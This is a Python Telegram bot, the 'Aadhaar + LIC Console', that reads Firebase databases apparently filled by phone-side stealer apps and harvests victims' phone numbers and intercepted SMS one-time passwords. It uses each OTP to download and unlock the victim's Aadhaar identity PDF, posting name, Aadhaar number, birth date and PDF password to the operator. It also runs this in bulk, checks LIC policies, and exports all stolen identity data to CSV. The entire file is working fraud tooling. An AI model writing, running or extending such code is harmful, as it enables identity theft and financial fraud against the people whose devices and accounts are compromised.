import asyncio, csv, io, os, time
from aiogram import Bot, Dispatcher, F, Router
from aiogram.filters import Command, CommandStart
from aiogram.types import Message, CallbackQuery, BufferedInputFile

import config, store, aadhaar, lic, ui
from firebase import FirebaseSource, detect_map, extract

router = Router()
router.message.filter(F.from_user.id.in_(config.ADMIN_IDS))
router.callback_query.filter(F.from_user.id.in_(config.ADMIN_IDS))

PENDING: dict[int, dict] = {}     # admin -> setup state
ACTIVE: dict[int, int] = {}       # admin -> active source id
CACHE: dict[int, dict] = {}       # src -> {did: raw}
QUEUES: dict[tuple, asyncio.Queue] = {}
CAPTCHA: dict[int, asyncio.Future] = {}
STREAMS: dict[int, asyncio.Task] = {}

def bot_obj() -> Bot: return Bot.get_current()

# ---------------- ingest ----------------
async def ingest(src, did, rec):
    mp = store.get_map(src)
    if not mp: return
    phone, otp = extract(rec, mp)
    old = store.device(src, did)
    store.upsert_device(src, did, rec, phone, otp)
    if otp and (not old or old["otp"] != otp):
        q = QUEUES.setdefault((src, did), asyncio.Queue())
        q.put_nowait(otp)

async def on_event(src, ev, path, data):
    parts = [p for p in path.split("/") if p]
    cache = CACHE.setdefault(src, {})
    if ev == "put" and not parts:
        cache.clear()
        for did, rec in (data or {}).items(): await ingest(src, did, rec)
        return
    if not parts: return
    did = parts[0]
    if len(parts) == 1:
        if data is None: cache.pop(did, None)
        else: cache[did] = data; await ingest(src, did, data)
        return
    rec = cache.setdefault(did, {})
    if len(parts) == 2 and ev == "put":
        if data is None: rec.pop(parts[1], None)
        else: rec[parts[1]] = data
        await ingest(src, did, rec)

async def snapshot_loop(src, url, token):
    fs = FirebaseSource(url, token)
    while True:
        try:
            root = await fs.snapshot()
            CACHE[src] = {}
            for did, rec in root.items(): await ingest(src, did, rec)
        except Exception: pass
        await asyncio.sleep(config.SNAPSHOT_S)

async def start_stream(src, url, token):
    if src in STREAMS and not STREAMS[src].done(): return
    async def ev(e, p, d): await on_event(src, e, p, d)
    STREAMS[src] = asyncio.create_task(FirebaseSource(url, token).stream(ev))
    asyncio.create_task(snapshot_loop(src, url, token))

# ---------------- menu ----------------
@router.message(CommandStart())
async def start(m: Message):
    PENDING.pop(m.from_user.id, None)
    await m.answer("🔐 <b>Aadhaar + LIC Console</b>\n\nFirebase panel se shuru karein.",
                   reply_markup=ui.menu())

@router.message(Command("setdb"))
async def setdb(m: Message):
    arg = (m.text or "").partition(" ")[2].strip()
    if not arg: PENDING[m.from_user.id] = {"st": "url"}; return await m.answer("📡 Firebase DB URL bhejein:")
    await try_connect(m, arg, None)

@router.message(Command("setauth"))
async def setauth(m: Message):
    parts = (m.text or "").split(maxsplit=1)
    if len(parts) < 2: return await m.answer("Usage: /setauth &lt;db_token&gt; (phir /setdb dobara)")
    PENDING[m.from_user.id] = {"st": "auth", "token": parts[1].strip()}
    await m.answer("🔑 Token mila. Ab DB URL bhejein:")

@router.message(Command("setapi"))
async def setapi(m: Message):
    parts = (m.text or "").split(maxsplit=1)
    if len(parts) < 2: return await m.answer("Usage: /setapi &lt;base_url&gt; &lt;api_key&gt;")
    u, _, k = parts[1].partition(" ")
    config.API_URL, config.API_KEY = u.strip(), k.strip()
    await m.answer(f"⚙️ API set:\n<code>{ui.esc(config.API_URL)}</code>")

@router.message(Command("menu"))
async def menu_cmd(m: Message): await m.answer("🏠 Menu", reply_markup=ui.menu())

async def try_connect(m: Message, url: str, token):
    if not url.startswith("http"): return await m.answer("❌ URL http(s) se shuru hona chahiye.")
    fs = FirebaseSource(url, token)
    ok, msg = await fs.validate()
    if not ok: return await m.answer(f"❌ Connect fail: <code>{ui.esc(msg)}</code>")
    sid = store.add_source(m.from_user.id, url.rstrip("/"), token)
    try:
        root = await fs.snapshot()
        mp = detect_map(root or {})
    except Exception as e:
        return await m.answer(f"⚠️ Connected par read fail: <code>{ui.esc(e)}</code>")
    if not mp:
        return await m.answer("⚠️ Connect hua, par phone field auto-detect nahi hui.\n"
                              "Manually: <code>/map &lt;phone_key&gt; &lt;otp_key&gt;</code>")
    store.set_map(sid, mp)
    ACTIVE[m.from_user.id] = sid
    await start_stream(sid, url, token)
    await m.answer(f"✅ <b>Connected</b>\n📡 src #{sid}\n🔎 phone=<code>{mp['phone']}</code> otp=<code>{mp['otp']}</code>\n"
                   f"📦 devices: {len(root)}", reply_markup=ui.menu())

@router.message(Command("map"))
async def map_cmd(m: Message):
    sid = ACTIVE.get(m.from_user.id)
    if not sid: return await m.answer("Pehle /setdb")
    p = (m.text or "").split()
    if len(p) < 3: return await m.answer("Usage: /map &lt;phone_key&gt; &lt;otp_key&gt;")
    store.set_map(sid, {"phone": p[1], "otp": p[2]})
    await m.answer("✅ Mapping saved.")

# ---------------- text router ----------------
@router.message(F.text)
async def on_text(m: Message):
    st = PENDING.get(m.from_user.id)
    if not st: return await m.answer("🏠 Menu", reply_markup=ui.menu())
    if st["st"] == "url":
        PENDING.pop(m.from_user.id, None)
        await try_connect(m, m.text.strip(), st.get("token"))
    elif st["st"] == "auth":
        await m.answer("Ab DB URL bhejein:"); st["st"] = "url"

# ---------------- callbacks ----------------
@router.callback_query(F.data == "src:list")
async def src_list(c: CallbackQuery):
    rows = store.sources(c.from_user.id)
    if not rows: return await c.message.edit_text("Koi source nahi. /setdb se add karein.")
    txt = "📡 <b>Sources</b>\n\n"
    for s in rows:
        txt += f"#{s['id']} · {ui.esc(s['url'])}\n"
    kb = ui.InlineKeyboardBuilder()
    for s in rows: kb.button(text=f"#{s['id']}", callback_data=f"src:use:{s['id']}")
    kb.adjust(4)
    await c.message.edit_text(txt, reply_markup=kb.as_markup())

@router.callback_query(F.data.startswith("src:use:"))
async def src_use(c: CallbackQuery):
    sid = int(c.data.split(":")[2])
    s = [x for x in store.sources(c.from_user.id) if x["id"] == sid]
    if not s: return await c.answer("Not found", show_alert=True)
    ACTIVE[c.from_user.id] = sid
    await start_stream(sid, s[0]["url"], s[0]["token"])
    await c.message.edit_text(f"✅ Active: <code>{ui.esc(s[0]['url'])}</code>", reply_markup=ui.menu())

@router.callback_query(F.data == "dev:0" or F.data.startswith("dev:"))
async def dev_list(c: CallbackQuery):
    parts = c.data.split(":")
    if parts[1] in ("dl", "lic"): return
    idx = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Pehle source activate karein", show_alert=True)
    rows = store.devices(sid, 1, idx)
    if not rows: return await c.message.edit_text("Khali list.", reply_markup=ui.menu())
    d = rows[0]
    body, kb = ui.dev_card(d, sid, idx)
    try: await c.message.edit_text(body, reply_markup=kb)
    except Exception: pass

@router.callback_query(F.data.startswith("dev:dl:"))
async def dev_dl(c: CallbackQuery):
    _, _, sid, did = c.data.split(":", 3)
    await c.message.edit_text(f"⏳ <code>{ui.esc(did)}</code> — fetching...")
    asyncio.create_task(run_download(int(sid), did, c.message, c.from_user.id))

@router.callback_query(F.data.startswith("dev:lic:"))
async def dev_lic(c: CallbackQuery):
    _, _, sid, did = c.data.split(":", 3)
    asyncio.create_task(run_lic(int(sid), did, c.from_user.id))

# ---------------- aadhaar worker ----------------
async def run_download(src, did, msg, admin_id):
    d = store.device(src, did)
    if not d or not d["phone"]:
        return await msg.edit_text("❌ Phone missing.")
    q = QUEUES.setdefault((src, did), asyncio.Queue())
    while not q.empty(): q.get_nowait()
    async def wait_otp(phase):
        try: return await asyncio.wait_for(q.get(), config.OTP_TIMEOUT)
        except asyncio.TimeoutError: return None
    store.save_aadhaar(src, did, status="run")
    res = await aadhaar.download(src, did, d["phone"], wait_otp)
    if res.status != "ok":
        store.save_aadhaar(src, did, status=res.status, name=res.name, eid=res.eid)
        return await msg.edit_text(f"❌ <code>{ui.esc(did)}</code>\n{ui.esc(res.error)}")
    cap = (f"✅ <b>PDF UNLOCKED SUCCESSFULLY!</b>\n"
           f"👤 Name: <code>{ui.esc(res.name)}</code>\n🆔 EID: <code>{ui.esc(res.eid)}</code>\n"
           f"📱 Mobile: <code>{ui.esc(d['phone'])}</code>\n🔑 Password: <code>{ui.esc(res.pwd)}</code>\n"
           f"🪪 Aadhaar: <code>{ui.esc(res.aadhaar)}</code>\n🎂 DOB: <code>{ui.esc(res.dob)}</code>\n"
           f"⚧ {ui.esc(res.gender)}\n🆔 device: <code>{ui.esc(did)}</code>")
    kb = ui.InlineKeyboardBuilder()
    kb.button(text="✅ PDF UNLOCKED SUCCESSFULLY!", callback_data="noop")
    await msg.answer_document(BufferedInputFile(res.pdf, filename=f"{res.name}_Aadhaar.pdf"),
                              caption=cap, reply_markup=kb.as_markup())
    await msg.edit_text(f"✅ done — <code>{ui.esc(did)}</code>")

@router.callback_query(F.data == "noop")
async def noop(c: CallbackQuery): await c.answer("ok")

@router.callback_query(F.data == "bulk:aadhaar")
async def bulk_aadhaar(c: CallbackQuery):
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    rows = [d for d in store.devices(sid, 5000) if d["phone"] and d["aadhaar_status"] in ("new", "fail", "expire")]
    if not rows: return await c.message.edit_text("Kuch pending nahi.", reply_markup=ui.menu())
    await c.message.edit_text(f"⚡ {len(rows)} numbers queue me...")
    asyncio.create_task(bulk_run(sid, rows, c.message))

async def bulk_run(sid, rows, msg):
    ok = fail = 0
    for i, d in enumerate(rows, 1):
        try:
            await msg.edit_text(f"⚡ {i}/{len(rows)} · ✅{ok} ❌{fail}\n"
                                f"🆔 <code>{ui.esc(d['did'])}</code>\n📱 <code>{ui.esc(d['phone'])}</code>")
            before = store.device(sid, d["did"])
            q = QUEUES.setdefault((sid, d["did"]), asyncio.Queue())
            while not q.empty(): q.get_nowait()
            async def w(p):
                try: return await asyncio.wait_for(q.get(), config.OTP_TIMEOUT)
                except asyncio.TimeoutError: return None
            res = await aadhaar.download(sid, d["did"], d["phone"], w)
            if res.status == "ok":
                ok += 1
                await msg.answer_document(BufferedInputFile(res.pdf, filename=f"{res.name}_Aadhaar.pdf"),
                    caption=(f"✅ <b>{ui.esc(res.name)}</b>\n🪪 <code>{ui.esc(res.aadhaar)}</code> · "
                             f"🎂 {ui.esc(res.dob)}\n📱 {ui.esc(d['phone'])} · 🆔 <code>{ui.esc(d['did'])}</code>"))
            else:
                fail += 1
                store.save_aadhaar(sid, d["did"], status=res.status)
        except Exception:
            fail += 1
    await msg.edit_text(f"🏁 Done\n✅ {ok} · ❌ {fail}", reply_markup=ui.menu())

# ---------------- LIC ----------------
async def run_lic(src, did, admin_id):
    d = store.device(src, did)
    if not d or not d["phone"]: return
    if not d["dob"]:
        store.save_lic(src, did, "error", "DOB missing — pehle aadhaar fetch")
        return
    store.save_lic(src, did, "run")
    async def solver(shot):
        fut = asyncio.get_running_loop().create_future()
        CAPTCHA[admin_id] = fut
        await bot_obj().send_photo(admin_id, BufferedInputFile(shot, "cap.png"), caption=f"🧩 CAPTCHA — {did}")
        try: return await asyncio.wait_for(fut, 120)
        except asyncio.TimeoutError: return None
    st, note = await lic.check(d["phone"], d["dob"], solver)
    store.save_lic(src, did, st, note)

@router.message(F.photo)
async def captcha_reply(m: Message):
    fut = CAPTCHA.pop(m.from_user.id, None)
    if fut and not fut.done(): fut.set_result((m.caption or m.text or "").strip())

@router.callback_query(F.data == "bulk:lic")
async def bulk_lic(c: CallbackQuery):
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    rows = [d for d in store.devices(sid, 5000) if d["dob"] and d["lic_status"] in ("new", "error")]
    if not rows: return await c.message.edit_text("LIC ke liye kuch pending nahi.", reply_markup=ui.menu())
    await c.message.edit_text(f"🏦 {len(rows)} LIC checks...")
    ok = fail = 0
    for i, d in enumerate(rows, 1):
        st, note = await lic.check(d["phone"], d["dob"], None)
        store.save_lic(sid, d["did"], st, note)
        ok += st == "ok"; fail += st != "ok"
        if i % 5 == 0:
            await c.message.edit_text(f"🏦 {i}/{len(rows)} · 🟢{ok} 🔴{fail}")
    await c.message.edit_text(f"🏁 LIC done\n🟢 {ok} · 🔴 {fail}", reply_markup=ui.menu())

# ---------------- export ----------------
@router.callback_query(F.data == "exp")
async def export(c: CallbackQuery):
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["device_id", "phone", "name", "aadhaar", "dob", "gender", "password",
                "aadhaar_status", "lic_status", "lic_note"])
    for d in store.devices(sid, 100000):
        w.writerow([d["did"], d["phone"], d["name"], d["aadhaar_no"], d["dob"], d["gender"],
                    d["pwd"], d["aadhaar_status"], d["lic_status"], d["lic_note"]])
    await c.message.answer_document(BufferedInputFile(buf.getvalue().encode(), "report.csv"))

async def main():
    store.init()
    bot = Bot(config.BOT_TOKEN)
    dp = Dispatcher()
    dp.include_router(router)
    for s in store.sources():
        if store.get_map(s["id"]): await start_stream(s["id"], s["url"], s["token"])
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
